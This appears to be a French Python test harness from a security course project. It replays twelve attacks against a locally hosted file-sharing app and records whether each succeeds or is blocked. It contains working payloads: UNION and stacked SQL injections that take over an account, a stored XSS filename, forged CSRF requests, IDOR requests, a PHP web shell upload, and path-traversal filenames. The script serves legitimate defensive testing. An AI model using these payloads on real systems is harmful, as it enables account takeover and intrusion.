"""Campagne d'attaques automatisée (Module 5) — à rejouer sur les deux versions.

Usage (application lancée en local uniquement) :
  version vulnérable : python attacks/run_attacks.py --url http://127.0.0.1:5000 --label vulnerable
  version sécurisée  : python attacks/run_attacks.py --url https://127.0.0.1:5443 --label secure \
                         --ca pki/ca/ca.cert.pem

Le script crée ses propres comptes fictifs (suffixe aléatoire), exécute chaque attaque,
puis écrit les preuves dans docs/preuves/attaques_<label>.md et .json.
Résultat de chaque attaque : RÉUSSIE (faille exploitable) ou BLOQUÉE (contre-mesure efficace).

Règle d'éthique du projet : ne jamais viser autre chose que 127.0.0.1 / localhost.
"""
import argparse
import html
import datetime as dt
import json
import os
import re
import secrets
import sys
from urllib.parse import urlparse

import bcrypt
import requests

PDF = b"%PDF-1.4\n% document de test (donnees fictives)\n%%EOF\n"
PASSWORD = "Test-Campagne-2026!"


class App:
    """Navigateur minimal : garde les cookies et ajoute le jeton CSRF s'il existe."""

    def __init__(self, base, verify):
        self.base = base.rstrip("/")
        self.verify = verify
        self.s = requests.Session()

    def get(self, path, **kw):
        return self.s.get(self.base + path, verify=self.verify, timeout=30, **kw)

    def csrf(self, path):
        m = re.search(r'name="csrf_token" value="([^"]+)"', self.get(path).text)
        return m.group(1) if m else None

    def post(self, path, data=None, files=None, form_page=None, with_csrf=True, **kw):
        data = dict(data or {})
        if with_csrf:
            token = self.csrf(form_page or path)
            if token:
                data["csrf_token"] = token
        return self.s.post(self.base + path, data=data, files=files, verify=self.verify,
                           timeout=60, **kw)

    def register(self, email, pw=PASSWORD):
        return self.post("/register", {"email": email, "password": pw})

    def login(self, email, pw=PASSWORD):
        return self.post("/login", {"email": email, "password": pw})

    def logout(self):
        page = self.get("/dashboard").text
        if 'action="/logout"' in page:
            return self.post("/logout", form_page="/dashboard")
        return self.get("/logout")

    def whoami(self):
        r = self.get("/dashboard")
        m = re.search(r"Déconnexion \(([^)]+)\)", r.text)
        return m.group(1) if m else None

    def upload(self, name, content):
        return self.post("/upload", files={"file": (name, content, "application/octet-stream")},
                         form_page="/upload")

    def file_ids(self):
        return re.findall(r"/download/([0-9a-f-]{36}|\d+)", self.get("/dashboard").text)


def snippet(text, needle=None, width=160):
    text = html.unescape(text or "")
    if needle and needle in text:
        i = text.index(needle)
        text = text[max(0, i - 40): i + width]
    flash = re.findall(r'class="flash">([^<]+)<', text)
    if flash and not needle:
        return " / ".join(f.strip() for f in flash)
    if "Mes fichiers" in text:
        return "aucun message, tableau de bord affiché"
    return re.sub(r"\s+", " ", text[:width]).strip()


def run(url, label, ca):
    host = urlparse(url).hostname
    if host not in ("127.0.0.1", "localhost"):
        sys.exit("Refus : cette campagne ne vise que l'application locale (127.0.0.1).")
    verify = ca if ca else True
    tag = secrets.token_hex(3)
    alice, bob, eve, victim = (f"{n}.{tag}@example.com" for n in ("alice", "bob", "eve", "victim"))
    results = []

    def record(aid, name, owasp, vuln, success, method, evidence):
        results.append({"id": aid, "attaque": name, "owasp": owasp, "faille": vuln,
                        "resultat": "RÉUSSIE" if success else "BLOQUÉE",
                        "methode": method, "preuve": evidence})
        print(f"{aid:4} {'RÉUSSIE' if success else 'BLOQUÉE':8} {name}")

    # ---- mise en place : comptes fictifs et fichiers d'Alice
    for who in (alice, bob, eve, victim):
        App(url, verify).register(who)
    a = App(url, verify)
    a.login(alice)
    a.upload("contrat.pdf", PDF)
    a.upload("facture_privee.pdf", PDF)
    # on retrouve l'identifiant de chaque fichier par son nom dans le tableau de bord
    page = a.get("/dashboard").text
    rows = re.findall(r"<td>([^<]+)</td>.*?/download/([0-9a-f-]{36}|\d+)", page, re.S)
    by_name = {n.strip(): i for n, i in rows}
    contract_id, private_id = by_name["contrat.pdf"], by_name["facture_privee.pdf"]
    a.post(f"/share/{contract_id}", {"recipient_email": bob})
    print(f"Cible : {url} ({label}) — comptes *.{tag}@example.com\n")

    # A01 — injection SQL : contournement de la connexion par UNION
    forged = bcrypt.hashpw(b"Pirate-2026!xx", bcrypt.gensalt(4)).decode()
    payload = (f"' UNION SELECT id, email, '{forged}', public_key_pem, private_key_pem, "
               f"certificate_pem, created_at FROM users WHERE email='{alice}' -- ")
    x = App(url, verify)
    r = x.post("/login", {"email": payload, "password": "Pirate-2026!xx"})
    who = x.whoami()
    record("A01", "Injection SQL : connexion en tant qu'Alice sans son mot de passe",
           "A03 Injection", "V2", who == alice,
           "POST /login, email = " + payload.replace(forged, "<haché bcrypt choisi>"),
           f"HTTP {r.status_code}, session obtenue : {who or 'aucune'}")

    # A02 — injection SQL : message d'erreur SQL affiché
    x = App(url, verify)
    r = x.post("/login", {"email": "'", "password": "x"})
    leak = re.search(r"(Erreur SQL[^<]*|syntax error[^<]*|unrecognized token[^<]*)", r.text)
    record("A02", "Injection SQL : fuite du message d'erreur de la base", "A05 Mauvaise configuration",
           "V7", bool(leak), "POST /login, email = '",
           html.unescape(leak.group(1)) if leak else f"HTTP {r.status_code}, message : {snippet(r.text)}")

    # A03 — XSS stocké via le nom de fichier
    xss_name = "<img src=x onerror=alert(document.domain)>.pdf"
    r = a.upload(xss_name, PDF)
    dash = a.get("/dashboard")
    raw = "<img src=x onerror=alert(document.domain)>" in dash.text
    csp = dash.headers.get("Content-Security-Policy", "absente")
    record("A03", "XSS stocké : script dans le nom d'un fichier déposé", "A03 Injection", "V12", raw,
           f"Dépôt d'un PDF nommé {xss_name}, puis affichage du tableau de bord",
           ("balise <img onerror> rendue telle quelle dans /dashboard" if raw else
            f"dépôt : {snippet(r.text)} ; nom non rendu en HTML") + f" ; CSP : {csp}")

    # A04 — CSRF : un site tiers fait partager le contrat d'Alice avec Eve
    r = a.post(f"/share/{contract_id}", {"recipient_email": eve}, with_csrf=False,
               headers={"Origin": "http://evil.example", "Referer": "http://evil.example/piege.html"})
    e = App(url, verify)
    e.login(eve)
    got = "contrat.pdf" in e.get("/dashboard").text
    record("A04", "CSRF : partage forcé du contrat d'Alice vers Eve", "A01 Contrôle d'accès", "V3",
           got, f"POST /share/{contract_id} avec le cookie d'Alice, sans jeton, Origin evil.example",
           f"HTTP {r.status_code} ; contrat visible par Eve : {'oui' if got else 'non'}")

    # A05 — IDOR : Eve télécharge la facture privée d'Alice en changeant l'identifiant
    r = e.get(f"/download/{private_id}")
    leaked = r.status_code == 200 and r.content.startswith(b"%PDF")
    record("A05", "IDOR : lecture du fichier privé d'un autre utilisateur", "A01 Contrôle d'accès",
           "V8", leaked, f"Eve : GET /download/{private_id} (fichier jamais partagé avec elle)",
           f"HTTP {r.status_code}, {len(r.content)} octets, début : {r.content[:8]!r}")

    # A06 — IDOR : Eve se partage elle-même la facture d'Alice
    r = e.post(f"/share/{private_id}", {"recipient_email": eve}, form_page="/dashboard")
    got = "facture_privee.pdf" in e.get("/dashboard").text
    record("A06", "IDOR : auto-partage d'un fichier d'autrui", "A01 Contrôle d'accès", "V8", got,
           f"Eve : POST /share/{private_id} avec son propre email",
           f"HTTP {r.status_code} ; facture visible par Eve : {'oui' if got else 'non'}")

    # A07 — cookie de session sans attributs de sécurité
    x = App(url, verify)
    r = x.post("/login", {"email": bob, "password": PASSWORD}, allow_redirects=False)
    cookie = r.headers.get("Set-Cookie", "")
    missing = [f for f in ("Secure", "HttpOnly", "SameSite") if f.lower() not in cookie.lower()]
    record("A07", "Session : cookie sans Secure / HttpOnly / SameSite", "A07 Authentification",
           "V4", bool(missing), "Lecture de l'en-tête Set-Cookie après connexion de Bob",
           (f"attributs absents : {', '.join(missing)}" if missing else "Secure, HttpOnly et SameSite présents")
           + f" ; Set-Cookie : {cookie[:60]}…")

    # A08 — réutilisation d'un cookie volé après déconnexion
    stolen = dict(x.s.cookies)
    x.logout()
    thief = App(url, verify)
    thief.s.cookies.update(stolen)
    who = thief.whoami()
    record("A08", "Session : cookie copié encore valide après déconnexion", "A07 Authentification",
           "V4", who == bob, "Copie du cookie de Bob, déconnexion de Bob, réutilisation du cookie",
           f"session après déconnexion : {who or 'refusée (retour à la connexion)'}")

    # A09 — téléversements malveillants
    cases = [("shell.php", b"<?php system($_GET['c']); ?>", "script PHP"),
             ("facture.pdf.exe", b"MZ\x90\x00 executable", "double extension .pdf.exe"),
             ("rapport.pdf", b"<html><script>alert(1)</script></html>", "type falsifié (HTML nommé .pdf)"),
             ("../../etc/passwd.pdf", PDF, "chemin avec ../"),
             ("gros.pdf", PDF + b"0" * (11 * 1024 * 1024), "fichier de 11 Mo")]
    accepted = []
    for name, content, desc in cases:
        r = a.upload(name, content)
        if "déposé" in r.text and "refusé" not in r.text:
            accepted.append(desc)
    record("A09", "Téléversement malveillant (5 cas)", "A04 Conception non sécurisée", "V11",
           bool(accepted), "Dépôt de : " + ", ".join(d for _, _, d in cases),
           f"{len(accepted)}/5 acceptés" + (f" ({', '.join(accepted)})" if accepted else ""))

    # A10 — énumération des comptes par les messages d'erreur
    x = App(url, verify)
    m1 = snippet(x.post("/login", {"email": f"inconnu.{tag}@example.com", "password": "x"}).text)
    m2 = snippet(x.post("/login", {"email": bob, "password": "Mauvais-mdp-2026!"}).text)
    record("A10", "Énumération des comptes par message d'erreur", "A07 Authentification", "V7",
           m1 != m2, "Connexion avec un email inconnu, puis avec l'email de Bob et un faux mot de passe",
           f"email inconnu : « {m1} » ; mauvais mot de passe : « {m2} »")

    # A11 — force brute : 6 essais faux puis le bon mot de passe
    x = App(url, verify)
    for i in range(6):
        x.post("/login", {"email": victim, "password": f"Essai-{i}-Faux!"})
    r = x.post("/login", {"email": victim, "password": PASSWORD})
    who = x.whoami()
    record("A11", "Force brute : connexion après 6 essais ratés", "A07 Authentification", "V6",
           who == victim, "6 mots de passe faux puis le bon, sur le même compte",
           f"connexion finale : {'acceptée' if who == victim else 'refusée'} ; message : {snippet(r.text)}")

    # A12 — injection SQL empilée à l'inscription : prise de contrôle du compte d'Alice
    new_hash = bcrypt.hashpw(b"Pirate-2026!yy", bcrypt.gensalt(4)).decode()
    payload = (f"x{tag}@evil.example', 'x'); UPDATE users SET password_hash='{new_hash}' "
               f"WHERE email='{alice}'; -- ")
    r = App(url, verify).register(payload)
    x = App(url, verify)
    x.login(alice, "Pirate-2026!yy")
    who = x.whoami()
    record("A12", "Injection SQL empilée : mot de passe d'Alice remplacé", "A03 Injection", "V1",
           who == alice, "POST /register, email = " + payload.replace(new_hash, "<haché bcrypt choisi>"),
           f"inscription : HTTP {r.status_code} ; connexion d'Alice avec le mot de passe de l'attaquant : "
           f"{'acceptée' if who == alice else 'refusée'}")

    return results


def write_reports(results, label, url, out_dir):
    os.makedirs(out_dir, exist_ok=True)
    stamp = dt.datetime.now().strftime("%Y-%m-%d %H:%M")
    with open(os.path.join(out_dir, f"attaques_{label}.json"), "w", encoding="utf-8") as f:
        json.dump({"cible": url, "version": label, "date": stamp, "resultats": results}, f,
                  ensure_ascii=False, indent=2)
    ok = sum(r["resultat"] == "RÉUSSIE" for r in results)
    lines = [f"# Campagne d'attaques : version {label}", "",
             f"Cible : `{url}` · exécutée le {stamp} · {ok}/{len(results)} attaques réussies", "",
             "| # | Attaque | OWASP | Faille | Résultat |", "|---|---|---|---|---|"]
    lines += [f"| {r['id']} | {r['attaque']} | {r['owasp']} | {r['faille']} | **{r['resultat']}** |"
              for r in results]
    for r in results:
        lines += ["", f"## {r['id']} : {r['attaque']}", "",
                  f"- Méthode : `{r['methode']}`", f"- Preuve : {r['preuve']}",
                  f"- Résultat : **{r['resultat']}**"]
    path = os.path.join(out_dir, f"attaques_{label}.md")
    with open(path, "w", encoding="utf-8") as f:
        f.write("\n".join(lines) + "\n")
    print(f"\n{ok}/{len(results)} attaques réussies. Preuves : {path}")


if __name__ == "__main__":
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--url", required=True)
    p.add_argument("--label", required=True, choices=["vulnerable", "secure"])
    p.add_argument("--ca", help="certificat de l'AC locale pour vérifier le HTTPS")
    p.add_argument("--out", default=os.path.join("docs", "preuves"))
    args = p.parse_args()
    write_reports(run(args.url, args.label, args.ca), args.label, args.url, args.out)
